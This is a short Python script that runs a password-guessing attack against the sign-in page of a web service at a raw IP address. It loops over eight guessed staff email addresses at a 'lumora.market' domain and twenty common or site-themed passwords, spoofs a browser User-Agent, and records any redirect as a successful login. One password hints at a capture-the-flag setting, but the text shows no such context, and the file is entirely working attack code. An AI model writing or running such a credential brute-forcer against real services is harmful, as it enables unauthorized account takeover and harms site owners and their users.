import urllib.request, urllib.parse, urllib.error
B="http://20.207.193.56:8800"
UA="Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/152.0.0.0 Safari/537.36"
emails=["admin@lumora.market","staff@lumora.market","ops@lumora.market","team@lumora.market","support@lumora.market","sales@lumora.market","operator@lumora.market","help@lumora.market"]
pws=["lumora","lumora123","lumora2026","password","password123","admin","admin123","staff","staff123","changeme","letmein","secret","bypassctf","devjr","750","bond750","lumora.market","welcome","welcome123","test1234"]
class NR(urllib.request.HTTPRedirectHandler):
    def redirect_request(self,*a,**k): return None
op=urllib.request.build_opener(NR)
hits=[]
for e in emails:
    for p in pws:
        data=urllib.parse.urlencode({"email":e,"password":p}).encode()
        r=urllib.request.Request(B+"/signin", data=data, headers={"User-Agent":UA,"Content-Type":"application/x-www-form-urlencoded"})
        try:
            with op.open(r, timeout=15) as resp: code=resp.status
            body=''
        except urllib.error.HTTPError as ex: code=ex.code; body=''
        except Exception as ex: print("ERR",e,p,str(ex)[:40], flush=True); continue
        if code==302:
            print("SUCCESS!", e, p, flush=True); hits.append((e,p))
print("done", len(emails)*len(pws), "tries; hits:", hits)
